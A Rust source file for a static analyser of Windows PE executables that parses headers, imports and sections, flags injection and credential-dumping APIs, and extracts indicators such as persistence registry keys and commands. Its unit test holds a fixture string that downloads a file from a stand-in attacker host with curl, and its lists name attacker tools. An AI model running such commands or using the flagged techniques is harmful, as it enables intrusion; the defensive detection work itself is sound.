use std::collections::HashSet;
use std::fs;
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

use crate::redact::Redactor;
use crate::crypto::{hash_file_sha256_md5, md5_bytes, shannon_entropy, verify_authenticode, SignatureInfo, TrustStatus};

#[derive(Clone, Debug)]
pub struct PeSectionInfo {
    pub name: String,
    pub virtual_addr: u32,
    pub virtual_size: u32,
    pub raw_offset: u32,
    pub raw_size: u32,
    pub entropy: f32,
    pub readable: bool,
    pub writable: bool,
    pub executable: bool,
    pub is_rwx: bool,
    pub is_high_entropy: bool,
}

impl PeReport {
    pub fn redact_pii(&mut self) {
        let redactor = Redactor::from_environment();
        // The addresses are evidence from the file, not details of this machine, so they stay
        self.file_path = redactor.names(&self.file_path);
        self.pdb_path = redactor.names(&self.pdb_path);
        self.export_name = redactor.names(&self.export_name);
        for list in [&mut self.ioc_reg_paths, &mut self.ioc_commands] {
            list.iter_mut().for_each(|s| *s = redactor.names(s));
        }
    }
}

impl PeSectionInfo {
    pub fn perm_string(&self) -> String {
        format!(
            "{}{}{}",
            if self.readable { 'R' } else { '-' },
            if self.writable { 'W' } else { '-' },
            if self.executable { 'X' } else { '-' }
        )
    }
}

#[derive(Clone, Debug)]
pub struct FlaggedImport {
    pub dll: String,
    pub api: String,
    pub capability: &'static str,
    pub severity: &'static str, // "HIGH" | "MEDIUM" | "INFO"
}

#[derive(Clone, Debug)]
pub struct PeReport {
    pub file_path: String,
    pub file_name: String,
    pub file_size: u64,
    pub sha256: String,
    pub md5: String,
    pub imphash: String,
    pub compile_timestamp: u32,
    pub compile_utc: String,
    pub pdb_path: String,
    pub export_count: u32,
    pub export_name: String,
    pub overall_entropy: f32,
    pub signature: SignatureInfo,
    pub is_valid_pe: bool,
    pub error_note: Option<String>,
    pub arch: &'static str,
    pub subsystem: &'static str,
    pub is_dll: bool,
    pub has_aslr: bool,
    pub has_high_entropy_va: bool,
    pub has_dep: bool,
    pub has_cfg: bool,
    pub has_force_integrity: bool,
    pub has_no_seh: bool,
    pub has_embedded_sig_dir: bool,
    pub overlay_bytes: u64,
    pub overlay_entropy: f32,
    pub rule_hits: Vec<String>,
    pub sections: Vec<PeSectionInfo>,
    pub imported_dll_count: usize,
    pub imported_api_count: usize,
    pub flagged_imports: Vec<FlaggedImport>,
    pub ioc_urls: Vec<String>,
    pub ioc_ips: Vec<String>,
    pub ioc_reg_paths: Vec<String>,
    pub ioc_commands: Vec<String>,
    pub risk_notes: Vec<String>,
}

/// Hashes the file, checks its signature and parses it as a PE image.
pub fn analyze_pe_file(path: &str) -> PeReport {
    let file_name = Path::new(path)
        .file_name()
        .map(|s| s.to_string_lossy().into_owned())
        .unwrap_or_else(|| path.to_string());

    let meta_size = fs::metadata(path).map(|m| m.len()).unwrap_or(0);
    let (sha256, md5) = hash_file_sha256_md5(path)
        .unwrap_or_else(|| (String::from("(unreadable)"), String::from("(unreadable)")));
    let signature = verify_authenticode(path);

    // Cap full memory read to 64 MB for static parsing so huge installers never exhaust memory
    let data = match fs::File::open(path) {
        Ok(mut f) => {
            use std::io::Read;
            let cap = (meta_size as usize).min(64 * 1024 * 1024);
            let mut buf = Vec::with_capacity(cap.min(4 * 1024 * 1024));
            let _ = (&mut f).take(cap as u64).read_to_end(&mut buf);
            buf
        }
        Err(e) => {
            return empty_report(
                path,
                &file_name,
                meta_size,
                sha256,
                md5,
                signature,
                Some(format!("Unable to open file: {}", e)),
            );
        }
    };

    let mut report = parse_pe_bytes(path, &file_name, meta_size, &data, sha256, md5, signature);
    finalize_risk_notes(&mut report);
    report
}

/// Pure-byte PE parser (also directly unit-testable on synthetic PE fixtures).
pub fn parse_pe_bytes(
    file_path: &str,
    file_name: &str,
    file_size: u64,
    data: &[u8],
    sha256: String,
    md5: String,
    signature: SignatureInfo,
) -> PeReport {
    let overall_entropy = shannon_entropy(&data[..data.len().min(4 * 1024 * 1024)]);

    if data.len() < 64 || &data[0..2] != b"MZ" {
        let mut r = empty_report(
            file_path,
            file_name,
            file_size,
            sha256,
            md5,
            signature,
            Some("Not a Windows MZ/PE binary".to_string()),
        );
        r.overall_entropy = overall_entropy;
        extract_string_iocs(&data[..data.len().min(4 * 1024 * 1024)], &mut r);
        return r;
    }

    let pe_off = read_u32(data, 0x3C).unwrap_or(0) as usize;
    if pe_off + 24 > data.len() || &data[pe_off..pe_off + 4] != b"PE\0\0" {
        let mut r = empty_report(
            file_path,
            file_name,
            file_size,
            sha256,
            md5,
            signature,
            Some("Invalid NT PE signature".to_string()),
        );
        r.overall_entropy = overall_entropy;
        return r;
    }

    let coff_off = pe_off + 4;
    let machine = read_u16(data, coff_off).unwrap_or(0);
    let num_sections = read_u16(data, coff_off + 2).unwrap_or(0) as usize;
    let compile_timestamp = read_u32(data, coff_off + 4).unwrap_or(0);
    let compile_utc = format_unix_utc(compile_timestamp);
    let opt_size = read_u16(data, coff_off + 16).unwrap_or(0) as usize;
    let coff_chars = read_u16(data, coff_off + 18).unwrap_or(0);

    let arch = match machine {
        0x8664 => "x64 (AMD64)",
        0x014C => "x86 (i386)",
        0xAA64 => "ARM64",
        0x01C4 => "ARM Thumb-2",
        _ => "Unknown Arch",
    };
    let is_dll = (coff_chars & 0x2000) != 0;

    let opt_off = coff_off + 20;
    let opt_magic = read_u16(data, opt_off).unwrap_or(0);
    let is_pe32_plus = opt_magic == 0x20B;
    let subsystem_code = read_u16(data, opt_off + 68).unwrap_or(0);
    let dll_chars = read_u16(data, opt_off + 70).unwrap_or(0);

    let subsystem = match subsystem_code {
        1 => "Native / Driver",
        2 => "Windows GUI",
        3 => "Windows Console",
        10..=13 => "EFI",
        _ => "Other",
    };

    let has_high_entropy_va = (dll_chars & 0x0020) != 0;
    let has_aslr = (dll_chars & 0x0040) != 0;
    let has_force_integrity = (dll_chars & 0x0080) != 0;
    let has_dep = (dll_chars & 0x0100) != 0;
    let has_no_seh = (dll_chars & 0x0400) != 0;
    let has_cfg = (dll_chars & 0x4000) != 0;

    let dd_off = if is_pe32_plus { opt_off + 112 } else { opt_off + 96 };
    let num_rva = read_u32(data, dd_off.saturating_sub(4)).unwrap_or(0) as usize;
    let export_rva = if num_rva > 0 {
        read_u32(data, dd_off).unwrap_or(0)
    } else {
        0
    };
    let import_rva = if num_rva > 1 {
        read_u32(data, dd_off + 8).unwrap_or(0)
    } else {
        0
    };
    let sig_dir_size = if num_rva > 4 {
        read_u32(data, dd_off + 36).unwrap_or(0)
    } else {
        0
    };
    let (debug_rva, debug_size) = if num_rva > 6 {
        (
            read_u32(data, dd_off + 48).unwrap_or(0),
            read_u32(data, dd_off + 52).unwrap_or(0),
        )
    } else {
        (0, 0)
    };

    // Parse Section Table
    let sec_table_off = opt_off + opt_size;
    let mut sections = Vec::with_capacity(num_sections.min(64));
    for i in 0..num_sections.min(64) {
        let so = sec_table_off + i * 40;
        if so + 40 > data.len() {
            break;
        }
        let raw_name = &data[so..so + 8];
        let name_end = raw_name.iter().position(|&b| b == 0).unwrap_or(8);
        let name = String::from_utf8_lossy(&raw_name[..name_end]).into_owned();
        let virtual_size = read_u32(data, so + 8).unwrap_or(0);
        let virtual_addr = read_u32(data, so + 12).unwrap_or(0);
        let raw_size = read_u32(data, so + 16).unwrap_or(0);
        let raw_offset = read_u32(data, so + 20).unwrap_or(0);
        let schars = read_u32(data, so + 36).unwrap_or(0);

        let readable = (schars & 0x4000_0000) != 0;
        let writable = (schars & 0x8000_0000) != 0;
        let executable = (schars & 0x2000_0000) != 0;
        let is_rwx = writable && executable;

        let entropy = if raw_size > 0 && (raw_offset as usize) < data.len() {
            let end = (raw_offset as usize).saturating_add(raw_size as usize).min(data.len());
            shannon_entropy(&data[raw_offset as usize..end])
        } else {
            0.0
        };

        sections.push(PeSectionInfo {
            name,
            virtual_addr,
            virtual_size,
            raw_offset,
            raw_size,
            entropy,
            readable,
            writable,
            executable,
            is_rwx,
            is_high_entropy: entropy >= 7.20 && raw_size >= 4096,
        });
    }

    // Parse Import Directory Table + compute Mandiant-standard Imphash
    let (imported_dll_count, imported_api_count, flagged_imports, imphash) =
        parse_imports(data, &sections, import_rva, is_pe32_plus);

    // Parse Export Directory & CodeView RSDS PDB debug path
    let (export_count, export_name) = parse_exports(data, &sections, export_rva);
    let pdb_path = parse_pdb_path(data, &sections, debug_rva, debug_size);

    // Compute PE Overlay (appended data after last raw section, excluding Authenticode cert directory)
    let max_sec_end = sections
        .iter()
        .map(|s| (s.raw_offset as u64).saturating_add(s.raw_size as u64))
        .max()
        .unwrap_or(0);
    let cert_adj = if sig_dir_size > 0 { sig_dir_size as u64 } else { 0 };
    let overlay_bytes = file_size.saturating_sub(max_sec_end).saturating_sub(cert_adj);
    let overlay_entropy = if overlay_bytes > 256 && (max_sec_end as usize) < data.len() {
        let ov_end = (max_sec_end as usize)
            .saturating_add((overlay_bytes as usize).min(2 * 1024 * 1024))
            .min(data.len());
        shannon_entropy(&data[max_sec_end as usize..ov_end])
    } else {
        0.0
    };

    let rule_hits: Vec<String> = crate::rules::match_rules_on_bytes(data)
        .into_iter()
        .map(|(r, ev)| format!("{} ({}): {}", r.id, r.mitre, ev))
        .collect();

    let mut report = PeReport {
        file_path: file_path.to_string(),
        file_name: file_name.to_string(),
        file_size,
        sha256,
        md5,
        imphash,
        compile_timestamp,
        compile_utc,
        pdb_path,
        export_count,
        export_name,
        overall_entropy,
        signature,
        is_valid_pe: true,
        error_note: None,
        arch,
        subsystem,
        is_dll,
        has_aslr,
        has_high_entropy_va,
        has_dep,
        has_cfg,
        has_force_integrity,
        has_no_seh,
        has_embedded_sig_dir: sig_dir_size > 0,
        overlay_bytes,
        overlay_entropy,
        rule_hits,
        sections,
        imported_dll_count,
        imported_api_count,
        flagged_imports,
        ioc_urls: Vec::new(),
        ioc_ips: Vec::new(),
        ioc_reg_paths: Vec::new(),
        ioc_commands: Vec::new(),
        risk_notes: Vec::new(),
    };

    extract_string_iocs(&data[..data.len().min(6 * 1024 * 1024)], &mut report);
    report
}

fn rva_to_offset(sections: &[PeSectionInfo], rva: u32) -> Option<usize> {
    for s in sections {
        let span = s.virtual_size.max(s.raw_size);
        if rva >= s.virtual_addr && rva < s.virtual_addr.saturating_add(span) {
            let delta = rva - s.virtual_addr;
            if delta < s.raw_size {
                return Some(s.raw_offset as usize + delta as usize);
            }
        }
    }
    None
}

fn parse_imports(
    data: &[u8],
    sections: &[PeSectionInfo],
    import_rva: u32,
    is_pe32_plus: bool,
) -> (usize, usize, Vec<FlaggedImport>, String) {
    let mut dll_count = 0usize;
    let mut api_count = 0usize;
    let mut flagged = Vec::new();
    let mut seen_flagged: HashSet<String> = HashSet::new();
    let mut imphash_tokens: Vec<String> = Vec::new();

    if import_rva == 0 {
        return (0, 0, flagged, String::new());
    }
    let Some(mut desc_off) = rva_to_offset(sections, import_rva) else {
        return (0, 0, flagged, String::new());
    };

    for _ in 0..256 {
        if desc_off + 20 > data.len() {
            break;
        }
        let orig_first_thunk = read_u32(data, desc_off).unwrap_or(0);
        let name_rva = read_u32(data, desc_off + 12).unwrap_or(0);
        let first_thunk = read_u32(data, desc_off + 16).unwrap_or(0);
        if orig_first_thunk == 0 && name_rva == 0 && first_thunk == 0 {
            break;
        }
        desc_off += 20;

        let dll_name = rva_to_offset(sections, name_rva)
            .and_then(|o| read_cstr(data, o, 128))
            .unwrap_or_default();
        if dll_name.is_empty() {
            continue;
        }
        dll_count += 1;
        let dll_stem = imphash_dll_stem(&dll_name);

        let thunk_rva = if orig_first_thunk != 0 {
            orig_first_thunk
        } else {
            first_thunk
        };
        let Some(mut t_off) = rva_to_offset(sections, thunk_rva) else {
            continue;
        };

        let step = if is_pe32_plus { 8 } else { 4 };
        for _ in 0..2048 {
            if t_off + step > data.len() {
                break;
            }
            let val = if is_pe32_plus {
                read_u64(data, t_off).unwrap_or(0)
            } else {
                read_u32(data, t_off).unwrap_or(0) as u64
            };
            t_off += step;
            if val == 0 {
                break;
            }
            api_count += 1;

            let is_ordinal = if is_pe32_plus {
                (val & (1u64 << 63)) != 0
            } else {
                (val & (1u64 << 31)) != 0
            };
            if is_ordinal {
                let ord = (val & 0xFFFF) as u16;
                imphash_tokens.push(format!("{}.ord{}", dll_stem, ord));
                continue;
            }
            let hint_rva = (val & 0x7FFF_FFFF) as u32;
            if let Some(h_off) = rva_to_offset(sections, hint_rva) {
                if let Some(api_name) = read_cstr(data, h_off + 2, 128) {
                    imphash_tokens.push(format!("{}.{}", dll_stem, api_name.to_ascii_lowercase()));
                    if let Some((cap, sev)) = classify_sensitive_api(&api_name) {
                        if seen_flagged.insert(api_name.clone()) {
                            flagged.push(FlaggedImport {
                                dll: dll_name.clone(),
                                api: api_name,
                                capability: cap,
                                severity: sev,
                            });
                        }
                    }
                }
            }
        }
    }

    flagged.sort_unstable_by(|a, b| {
        sev_rank(a.severity)
            .cmp(&sev_rank(b.severity))
            .then_with(|| a.capability.cmp(b.capability))
            .then_with(|| a.api.cmp(&b.api))
    });

    let imphash = compute_imphash_from_tokens(&imphash_tokens);
    (dll_count, api_count, flagged, imphash)
}

fn imphash_dll_stem(dll: &str) -> String {
    let low = dll.to_ascii_lowercase();
    low.strip_suffix(".dll")
        .or_else(|| low.strip_suffix(".ocx"))
        .or_else(|| low.strip_suffix(".sys"))
        .unwrap_or(&low)
        .to_string()
}

pub fn compute_imphash_from_tokens(tokens: &[String]) -> String {
    if tokens.is_empty() {
        return String::new();
    }
    let joined = tokens.join(",");
    md5_bytes(joined.as_bytes()).unwrap_or_default()
}

fn parse_exports(data: &[u8], sections: &[PeSectionInfo], export_rva: u32) -> (u32, String) {
    if export_rva == 0 {
        return (0, String::new());
    }
    let Some(off) = rva_to_offset(sections, export_rva) else {
        return (0, String::new());
    };
    if off + 40 > data.len() {
        return (0, String::new());
    }
    let name_rva = read_u32(data, off + 12).unwrap_or(0);
    let num_funcs = read_u32(data, off + 20).unwrap_or(0);
    let num_names = read_u32(data, off + 24).unwrap_or(0);
    let export_name = rva_to_offset(sections, name_rva)
        .and_then(|o| read_cstr(data, o, 128))
        .unwrap_or_default();
    (num_funcs.max(num_names), export_name)
}

fn parse_pdb_path(data: &[u8], sections: &[PeSectionInfo], debug_rva: u32, debug_size: u32) -> String {
    if debug_rva == 0 || debug_size < 28 {
        return String::new();
    }
    let Some(base_off) = rva_to_offset(sections, debug_rva) else {
        return String::new();
    };
    let count = ((debug_size as usize) / 28).min(16);
    for i in 0..count {
        let entry_off = base_off + i * 28;
        if entry_off + 28 > data.len() {
            break;
        }
        let dbg_type = read_u32(data, entry_off + 12).unwrap_or(0);
        let size_of_data = read_u32(data, entry_off + 16).unwrap_or(0) as usize;
        let addr_of_raw = read_u32(data, entry_off + 20).unwrap_or(0);
        let ptr_to_raw = read_u32(data, entry_off + 24).unwrap_or(0) as usize;
        if dbg_type != 2 || size_of_data < 25 {
            continue;
        }
        let raw_off = if ptr_to_raw > 0 && ptr_to_raw + 25 <= data.len() {
            ptr_to_raw
        } else if let Some(o) = rva_to_offset(sections, addr_of_raw) {
            o
        } else {
            continue;
        };
        if let Some(pdb) = extract_rsds_pdb(data, raw_off, size_of_data) {
            return pdb;
        }
    }
    String::new()
}

pub fn extract_rsds_pdb(data: &[u8], offset: usize, size: usize) -> Option<String> {
    if offset + 25 > data.len() || &data[offset..offset + 4] != b"RSDS" {
        return None;
    }
    let max_len = size.saturating_sub(24).min(512);
    read_cstr(data, offset + 24, max_len)
}

/// Formats a 32-bit Unix epoch COFF `TimeDateStamp` as UTC `YYYY-MM-DD HH:MM UTC` without crates.
pub fn format_unix_utc(ts: u32) -> String {
    if ts == 0 {
        return String::from("0 (Stripped / Reproducible)");
    }
    let secs = ts as i64;
    let days = secs.div_euclid(86_400);
    let rem = secs.rem_euclid(86_400);
    let hour = rem / 3600;
    let min = (rem % 3600) / 60;
    // Howard Hinnant civil_from_days algorithm (days since 1970-01-01)
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let doe = (z - era * 146_097) as u64;
    let yoe = (doe - doe / 1460 + doe / 36_524 - doe / 146_096) / 365;
    let y = yoe as i64 + era * 400;
    let doy = doe - (365 * yoe + yoe / 4 - yoe / 100);
    let mp = (5 * doy + 2) / 153;
    let d = doy - (153 * mp + 2) / 5 + 1;
    let m = if mp < 10 { mp + 3 } else { mp - 9 };
    let year = y + if m <= 2 { 1 } else { 0 };
    format!("{:04}-{:02}-{:02} {:02}:{:02} UTC", year, m, d, hour, min)
}

fn sev_rank(s: &str) -> u8 {
    match s {
        "HIGH" => 0,
        "MEDIUM" => 1,
        _ => 2,
    }
}

/// Windows APIs worth noting when a program imports them.
pub fn classify_sensitive_api(api: &str) -> Option<(&'static str, &'static str)> {
    let base = api.trim_end_matches(&['A', 'W'][..]);
    match base {
        // Process Injection / Hollowing / Remote Memory
        "VirtualAllocEx" | "WriteProcessMemory" | "CreateRemoteThread" | "CreateRemoteThreadEx"
        | "NtUnmapViewOfSection" | "ZwUnmapViewOfSection" | "QueueUserAPC" | "SetThreadContext"
        | "RtlCreateUserThread" | "NtCreateThreadEx" | "NtWriteVirtualMemory" => {
            Some(("Process Injection", "HIGH"))
        }
        // Credential / Token / Memory Dumping
        "MiniDumpWriteDump" | "LsaEnumerateLogonSessions" | "CredEnumerate" | "SamConnect"
        | "AdjustTokenPrivileges" | "ImpersonateLoggedOnUser" | "DuplicateTokenEx" => {
            Some(("Privilege / Creds", "HIGH"))
        }
        // Defense Evasion / Anti-Debug / Hook
        "AmsiScanBuffer" | "EtwEventWrite" | "SetWindowsHookEx" | "IsDebuggerPresent"
        | "CheckRemoteDebuggerPresent" | "VirtualProtect" | "VirtualProtectEx"
        | "NtSetInformationThread" => Some(("Evasion / Memory", "MEDIUM")),
        // Network / Downloader / C2
        "URLDownloadToFile" | "InternetOpen" | "InternetOpenUrl" | "InternetConnect"
        | "HttpOpenRequest" | "WinHttpOpen" | "WinHttpConnect" | "WSAStartup" | "connect" => {
            Some(("Network / HTTP", "INFO"))
        }
        // Persistence / Execution
        "CreateService" | "StartService" | "ChangeServiceConfig" | "RegSetValueEx"
        | "ShellExecute" | "ShellExecuteEx" | "WinExec" | "CreateProcess" => {
            Some(("Exec / Persist", "INFO"))
        }
        _ => None,
    }
}

/// Pulls URLs, addresses, registry paths and commands out of the ASCII and UTF-16 strings in `data`.
fn extract_string_iocs(data: &[u8], report: &mut PeReport) {
    let mut found = StringIocs::default();
    for text in ascii_strings(data).chain(utf16_strings(data)) {
        found.add(text.trim());
    }
    let sorted = |set: HashSet<String>| {
        let mut list: Vec<String> = set.into_iter().collect();
        list.sort();
        list
    };
    report.ioc_urls = sorted(found.urls);
    report.ioc_ips = sorted(found.ips);
    report.ioc_reg_paths = sorted(found.registry);
    report.ioc_commands = sorted(found.commands);
}

const MIN_STRING_LEN: usize = 7;

fn ascii_strings(data: &[u8]) -> impl Iterator<Item = String> + '_ {
    data.split(|&b| !is_printable_ascii(b))
        .filter(|run| run.len() >= MIN_STRING_LEN)
        .map(|run| String::from_utf8_lossy(run).into_owned())
}

fn utf16_strings(data: &[u8]) -> impl Iterator<Item = String> + '_ {
    // Strings may start at even or odd offsets
    (0..2usize).flat_map(move |start| {
        let mut chars = data.get(start..).unwrap_or(&[]).chunks_exact(2);
        std::iter::from_fn(move || loop {
            let mut run = String::new();
            let mut ended = true;
            for pair in chars.by_ref() {
                if pair[1] == 0 && is_printable_ascii(pair[0]) {
                    run.push(pair[0] as char);
                } else {
                    ended = false;
                    break;
                }
            }
            if run.len() >= MIN_STRING_LEN {
                return Some(run);
            }
            if ended {
                return None;
            }
        })
    })
}

#[derive(Default)]
struct StringIocs {
    urls: HashSet<String>,
    ips: HashSet<String>,
    registry: HashSet<String>,
    commands: HashSet<String>,
}

impl StringIocs {
    fn add(&mut self, text: &str) {
        const REGISTRY: [&str; 4] = [
            "currentversion\\run",
            "currentcontrolset\\services",
            "image file execution options",
            "windows defender\\exclusions",
        ];
        const COMMANDS: [&str; 7] = [
            "powershell", "cmd.exe /c", "vssadmin", "certutil", "mshta", "schtasks", "bcdedit",
        ];
        // Long strings are cut for display; the interesting part is kept
        let excerpt = |from: usize| text.chars().skip(from).take(220).collect::<String>();
        let lower = text.to_ascii_lowercase();

        // A URL is often in the middle of a command, so look for all of them first
        for scheme in ["http://", "https://"] {
            for (start, _) in lower.match_indices(scheme) {
                let url: String = text[start..]
                    .chars()
                    .take_while(|c| !c.is_whitespace() && !"\"'<>".contains(*c))
                    .take(220)
                    .collect();
                let boilerplate = ["schemas.microsoft.com", "www.w3.org"].iter().any(|s| url.contains(s));
                if url.len() >= 12 && !boilerplate && self.urls.len() < 20 {
                    self.urls.insert(url);
                }
            }
        }
        if let Some(at) = REGISTRY.iter().find_map(|key| lower.find(key)) {
            if self.registry.len() < 15 {
                self.registry.insert(excerpt(at.saturating_sub(60)));
            }
        } else if let Some(at) = COMMANDS.iter().find_map(|cmd| lower.find(cmd)) {
            if self.commands.len() < 15 {
                self.commands.insert(excerpt(at.saturating_sub(20)));
            }
        } else if self.ips.len() < 15 {
            self.ips.extend(extract_ipv4_token(text));
        }
    }
}

#[inline]
fn is_printable_ascii(b: u8) -> bool {
    (0x20..=0x7E).contains(&b)
}

fn extract_ipv4_token(s: &str) -> Option<String> {
    // Require the string itself to be a clean IPv4 (avoid matching DLL version strings like 10.0.26100.1)
    let tok = s.trim_matches(|c: char| !c.is_ascii_digit() && c != '.');
    let parts: Vec<&str> = tok.split('.').collect();
    if parts.len() != 4 {
        return None;
    }
    let mut octs = [0u8; 4];
    for (idx, p) in parts.iter().enumerate() {
        if p.is_empty() || p.len() > 3 || (p.len() > 1 && p.starts_with('0')) {
            return None;
        }
        octs[idx] = p.parse::<u8>().ok()?;
    }
    // Filter out non-routable / version-string noise (0.x, 127.x, x.x.0.0 manifest versions, 255.255.255.255)
    if octs[0] == 0
        || octs[0] == 127
        || (octs[2] == 0 && octs[3] == 0)
        || (octs[0] <= 2 && octs[1] == 0)
        || octs == [255, 255, 255, 255]
    {
        return None;
    }
    Some(format!("{}.{}.{}.{}", octs[0], octs[1], octs[2], octs[3]))
}

fn finalize_risk_notes(r: &mut PeReport) {
    if !r.is_valid_pe {
        r.risk_notes.extend(r.error_note.iter().map(|reason| format!("WARN: {}", reason)));
        return;
    }
    match r.signature.status {
        TrustStatus::Untrusted => r.risk_notes.push("CRITICAL: Authenticode signature failed verification or tampered".into()),
        TrustStatus::Unsigned => r.risk_notes.push("WARN: Binary is not Authenticode-signed".into()),
        _ => {}
    }
    if r.sections.iter().any(|s| s.is_rwx) {
        r.risk_notes.push("HIGH: Section with simultaneous Write + Execute (RWX) permissions detected".into());
    }
    if r.sections.iter().any(|s| s.is_high_entropy) {
        r.risk_notes.push("HIGH: High-entropy section (>= 7.20 bits/byte) — possible packing or encryption".into());
    }
    if !r.has_aslr || !r.has_dep {
        r.risk_notes.push("MEDIUM: Missing modern exploit mitigation (ASLR or DEP disabled)".into());
    }
    if r.compile_timestamp > 0 {
        let now_unix = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_secs())
            .unwrap_or(0);
        // Flag pre-1995 or future-dated COFF TimeDateStamp (common timestomping / deterministic hash artifact)
        if r.compile_timestamp < 788_918_400
            || (now_unix > 0 && (r.compile_timestamp as u64) > now_unix.saturating_add(86_400 * 30))
        {
            r.risk_notes.push(format!(
                "INFO: Unusual COFF compile timestamp ({}) — reproducible build hash or timestomping (T1070.006)",
                r.compile_utc
            ));
        }
    }
    if r.overlay_bytes > 4096 {
        r.risk_notes.push(format!(
            "WARN: Appended PE Overlay detected ({} KB, entropy {:.2}) — inspect for appended payload/installer",
            r.overlay_bytes / 1024,
            r.overlay_entropy
        ));
    }
    if !r.rule_hits.is_empty() {
        r.risk_notes.push(format!(
            "HIGH: Matched {} DFIR static rule(s): {}",
            r.rule_hits.len(),
            r.rule_hits[0]
        ));
    }
    let high_imp = r.flagged_imports.iter().filter(|i| i.severity == "HIGH").count();
    if high_imp > 0 {
        r.risk_notes.push(format!("INFO: Imports {} high-sensitivity injection/credential Win32 APIs", high_imp));
    }
}

fn empty_report(
    file_path: &str,
    file_name: &str,
    file_size: u64,
    sha256: String,
    md5: String,
    signature: SignatureInfo,
    error_note: Option<String>,
) -> PeReport {
    PeReport {
        file_path: file_path.to_string(),
        file_name: file_name.to_string(),
        file_size,
        sha256,
        md5,
        imphash: String::new(),
        compile_timestamp: 0,
        compile_utc: String::from("N/A"),
        pdb_path: String::new(),
        export_count: 0,
        export_name: String::new(),
        overall_entropy: 0.0,
        signature,
        is_valid_pe: false,
        error_note,
        arch: "N/A",
        subsystem: "N/A",
        is_dll: false,
        has_aslr: false,
        has_high_entropy_va: false,
        has_dep: false,
        has_cfg: false,
        has_force_integrity: false,
        has_no_seh: false,
        has_embedded_sig_dir: false,
        overlay_bytes: 0,
        overlay_entropy: 0.0,
        rule_hits: Vec::new(),
        sections: Vec::new(),
        imported_dll_count: 0,
        imported_api_count: 0,
        flagged_imports: Vec::new(),
        ioc_urls: Vec::new(),
        ioc_ips: Vec::new(),
        ioc_reg_paths: Vec::new(),
        ioc_commands: Vec::new(),
        risk_notes: Vec::new(),
    }
}

#[inline]
fn read_u16(b: &[u8], off: usize) -> Option<u16> {
    let sl = b.get(off..off + 2)?;
    Some(u16::from_le_bytes([sl[0], sl[1]]))
}

#[inline]
fn read_u32(b: &[u8], off: usize) -> Option<u32> {
    let sl = b.get(off..off + 4)?;
    Some(u32::from_le_bytes([sl[0], sl[1], sl[2], sl[3]]))
}

#[inline]
fn read_u64(b: &[u8], off: usize) -> Option<u64> {
    let sl = b.get(off..off + 8)?;
    Some(u64::from_le_bytes([sl[0], sl[1], sl[2], sl[3], sl[4], sl[5], sl[6], sl[7]]))
}

fn read_cstr(b: &[u8], off: usize, max_len: usize) -> Option<String> {
    if off >= b.len() {
        return None;
    }
    let slice = &b[off..b.len().min(off + max_len)];
    let end = slice.iter().position(|&c| c == 0).unwrap_or(slice.len());
    if end == 0 {
        return None;
    }
    Some(String::from_utf8_lossy(&slice[..end]).into_owned())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn iocs(data: &[u8]) -> PeReport {
        let unsigned = SignatureInfo {
            status: TrustStatus::Unsigned,
            signer: String::new(),
        };
        parse_pe_bytes("x", "x", data.len() as u64, data, String::new(), String::new(), unsigned)
    }

    #[test]
    fn finds_iocs_inside_longer_and_utf16_strings() {
        let r = iocs(b"\0cmd.exe /c curl http://evil.example/a.exe -o x\0");
        assert_eq!(r.ioc_urls, ["http://evil.example/a.exe"]);
        assert_eq!(r.ioc_commands.len(), 1);

        for pad in [0, 1] {
            let mut data = vec![1u8; 3 + pad];
            data.extend("https://c2.example/beacon".encode_utf16().flat_map(u16::to_le_bytes));
            data.extend([0, 0]);
            assert_eq!(iocs(&data).ioc_urls, ["https://c2.example/beacon"], "pad {pad}");
        }
    }

    #[test]
    fn survives_malformed_headers() {
        // A header full of 0xFF pushes every offset and size to its limit
        for pe_offset in [64u32, 0x7FFF_FFFF, u32::MAX] {
            for fill in [0x00, 0xFF, 0x7F] {
                let mut data = vec![fill; 2048];
                data[..2].copy_from_slice(b"MZ");
                data[0x3C..0x40].copy_from_slice(&pe_offset.to_le_bytes());
                data[64..68].copy_from_slice(b"PE\0\0");
                iocs(&data);
                iocs(&data[..100]);
            }
        }
    }

    #[test]
    fn computes_mandiant_imphash_timestamp_and_rsds_pdb() {
        let tokens = vec![
            format!("{}.{}", imphash_dll_stem("KERNEL32.dll"), "virtualalloc"),
            format!("{}.{}", imphash_dll_stem("ntdll.DLL"), "ntunmapviewofsection"),
        ];
        let ih = compute_imphash_from_tokens(&tokens);
        assert_eq!(ih.len(), 32);
        assert_eq!(
            ih,
            md5_bytes(b"kernel32.virtualalloc,ntdll.ntunmapviewofsection").unwrap()
        );

        assert_eq!(format_unix_utc(1_700_000_000), "2023-11-14 22:13 UTC");
        assert_eq!(format_unix_utc(0), "0 (Stripped / Reproducible)");

        let mut cv = Vec::new();
        cv.extend_from_slice(b"RSDS");
        cv.extend_from_slice(&[0u8; 20]); // 16-byte GUID + 4-byte age
        cv.extend_from_slice(b"C:\\build\\payload\\release\\agent.pdb\0");
        assert_eq!(
            extract_rsds_pdb(&cv, 0, cv.len()).as_deref(),
            Some(r"C:\build\payload\release\agent.pdb")
        );
    }
}
